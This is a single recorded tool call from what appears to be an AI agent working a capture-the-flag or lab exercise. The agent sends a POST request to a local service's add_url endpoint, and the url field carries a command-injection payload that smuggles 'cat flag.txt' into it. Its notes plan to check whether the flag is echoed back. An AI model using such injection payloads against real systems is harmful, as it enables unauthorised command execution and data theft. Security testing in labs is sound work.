# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 提交命令注入payload验证执行效果

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, timeout 10s","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://example.com\"; cat flag.txt #","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/add_url"},"human_readable_thought":"提交命令注入payload验证执行效果","identifier":"submit_cmdi_payload","next_movements":[{"content":"提交命令注入payload并观察响应","id":"cmdi_submit_cat_flag","op":"add"},{"content":"检查首页是否回显flag内容","id":"cmdi_check_homepage","op":"add"}]}
```

